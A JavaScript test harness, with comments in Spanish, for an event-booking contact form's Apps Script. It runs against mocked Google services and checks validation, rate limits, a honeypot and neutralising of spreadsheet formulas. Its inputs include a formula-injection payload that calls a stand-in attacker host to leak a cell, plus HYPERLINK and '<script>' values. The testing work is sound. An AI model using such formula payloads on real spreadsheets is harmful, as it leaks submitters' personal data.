// Apps Script del formulario, ejecutado con servicios de Google simulados (no envía nada real)
window.__prueba = (async () => {
  const fallos = [], ck = (c, m) => { if (!c) fallos.push(m); };
  const fuente = await (await fetch('/apps-script/contacto.gs?' + Date.now())).text();

  function entorno({ destino = 'equipo@ejemplo.com' } = {}) {
    const cache = {}, props = { HOJA_ID: 'hoja-prueba' }, filas = [], correos = [];
    if (destino) props.DESTINO = destino;
    const hoja = {
      getLastRow: () => filas.length + 1,
      getRange: (r, c, n) => ({ getValues: () => filas.slice(r - 2, r - 2 + n).map(f => [f[c - 1]]) }),
      appendRow: f => filas.push(f), getName: () => 'Solicitudes'
    };
    const g = {
      CacheService: { getScriptCache: () => ({
        get: k => { if (k.length > 250) throw new Error('Argumento demasiado largo: key'); return cache[k] ?? null; },
        put: (k, v) => { if (k.length > 250) throw new Error('Argumento demasiado largo: key'); cache[k] = v; },
        remove: k => { delete cache[k]; } }) },
      PropertiesService: { getScriptProperties: () => ({ getProperty: k => props[k] ?? null, setProperty: (k, v) => { props[k] = String(v); } }) },
      SpreadsheetApp: { openById: () => ({ getSheetByName: () => hoja, getSheets: () => [hoja], getUrl: () => 'https://docs.google.com/hoja' }) },
      LockService: { getScriptLock: () => ({ waitLock() {}, tryLock: () => true, releaseLock() {} }) },
      MailApp: { sendEmail: o => correos.push(o) },
      ContentService: { MimeType: { JSON: 'json' }, createTextOutput: s => ({ setMimeType() { return this; }, getContent: () => s }) },
      Utilities: {
        DigestAlgorithm: { MD5: 'MD5', SHA_256: 'SHA_256' },
        computeDigest: (alg, s) => { let h = 2166136261; const out = []; for (let i = 0; i < 16; i++) { for (const ch of s + i) h = Math.imul(h ^ ch.charCodeAt(0), 16777619); out.push(((h >>> 0) % 256) - 128); } return out; },
        formatDate: (d, z, f) => { const p = n => String(n).padStart(2, '0'); return f === 'yyyy-MM-dd' ? `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}` : String(d); },
        parseDate: s => new Date(s)
      },
      ScriptApp: {}, console: { log() {}, error() {} }
    };
    const nombres = Object.keys(g);
    const api = new Function(...nombres, fuente + '\nreturn { doPost, doGet };')(...nombres.map(n => g[n]));
    const post = p => { try { return JSON.parse(api.doPost({ parameter: p }).getContent()); } catch (e) { return { lanzo: e.message }; } };
    return { post, filas, correos, props };
  }
  const base = (extra = {}) => Object.assign({
    nombre: 'María José Hernández', correo: 'maria@ejemplo.com', telefono: '+503 7000-0000',
    fecha: 'sábado, 20 de febrero de 2027', evento: 'Boda', paquete: 'Paquete Celebración ($1,180 USD)',
    invitados: '100', mensaje: 'Queremos cotizar una boda.', website: ''
  }, extra);

  // Envío válido
  let E = entorno(), r = E.post(base());
  ck(r.ok === true && E.filas.length === 1 && E.correos.length === 1, 'envío válido se guarda y avisa: ' + JSON.stringify(r));
  ck(E.correos[0] && E.correos[0].to === 'equipo@ejemplo.com', 'el correo va al destino configurado en las propiedades del script');

  // 1. Folio: no se acepta el del navegador
  E = entorno(); r = E.post(base({ folio: '=IMAGE("https://atacante.ejemplo/x?d="&C2)' }));
  const folio = E.filas[0] && String(E.filas[0][1]);
  ck(r.ok && /^BN-\d{6}(-\d+)?$/.test(folio), 'el folio lo genera el servidor: ' + folio);
  ck(r.folio === folio, 'la respuesta devuelve el folio del servidor');

  // Fórmulas en los campos de texto siguen neutralizadas
  E = entorno(); E.post(base({ nombre: '=HYPERLINK("https://x.ejemplo","Ver") Pérez', mensaje: '+SUM(1,1) mensaje de prueba' }));
  ck(E.filas[0] && E.filas[0][2].startsWith("'=") && E.filas[0][9].startsWith("'+"), 'texto que empieza con fórmula queda como texto');

  // 2. Validación en el servidor
  const malos = {
    'nombre de 500 caracteres': { nombre: 'Ana ' + 'x'.repeat(500) },
    'nombre de una palabra': { nombre: 'Ana' },
    'teléfono con letras': { telefono: 'llámame ya' },
    'teléfono corto': { telefono: '1234' },
    'invitados 999': { invitados: '999' },
    'invitados no numérico': { invitados: 'cien' },
    'evento fuera de la lista': { evento: '<script>' },
    'paquete inventado': { paquete: 'Paquete Gratis' },
    'mensaje de 5000 caracteres': { mensaje: 'x'.repeat(5000) },
    'mensaje muy corto': { mensaje: 'hola' }
  };
  for (const [caso, extra] of Object.entries(malos)) {
    E = entorno(); r = E.post(base(extra));
    ck(r.ok === false && E.filas.length === 0 && E.correos.length === 0, 'rechaza ' + caso + ': ' + JSON.stringify(r).slice(0, 80));
  }
  E = entorno(); r = E.post(base({ paquete: 'Paquete Esencial — Pendiente de cotización (80 invitados; precio base $385 USD)', invitados: '80' }));
  ck(r.ok === true, 'acepta «Pendiente de cotización»: ' + JSON.stringify(r));

  // 3. Correo larguísimo: no revienta
  E = entorno(); r = E.post(base({ correo: 'a'.repeat(3000) + '@ejemplo.com' }));
  ck(!r.lanzo && r.ok === false, 'correo de 3000 caracteres se rechaza sin error: ' + JSON.stringify(r).slice(0, 80));
  E = entorno(); r = E.post(base({ correo: 'a'.repeat(250) + '@ejemplo.com' }));
  ck(!r.lanzo && r.ok === false, 'correo de 262 caracteres se rechaza sin error: ' + JSON.stringify(r).slice(0, 80));

  // 4. Límite general: cambiar de correo no evita el límite
  E = entorno(); let aceptados = 0;
  for (let i = 0; i < 40; i++) if (E.post(base({ correo: `bot${i}@ejemplo.com` })).ok) aceptados++;
  ck(aceptados <= 20 && E.correos.length <= 20, 'límite general por hora con correos distintos: ' + aceptados);
  ck(aceptados >= 10, 'el límite deja pasar un día normal de solicitudes: ' + aceptados);
  // por correo sigue existiendo
  E = entorno(); aceptados = 0;
  for (let i = 0; i < 8; i++) if (E.post(base()).ok) aceptados++;
  ck(aceptados === 5, 'límite por correo (5 por hora): ' + aceptados);

  // 5. Destino fuera del código
  ck(!/@grandecenter\.org/.test(fuente), 'el correo de destino no está escrito en el código');
  E = entorno({ destino: '' }); r = E.post(base());
  ck(r.ok === true && E.filas.length === 1 && E.correos.length === 0, 'sin destino configurado igual guarda la solicitud: ' + JSON.stringify(r));

  // Honeypot
  E = entorno(); r = E.post(base({ website: 'http://spam.ejemplo' }));
  ck(r.ok === true && E.filas.length === 0 && E.correos.length === 0, 'honeypot no guarda ni envía');

  return { ok: fallos.length === 0, fallos };
})()
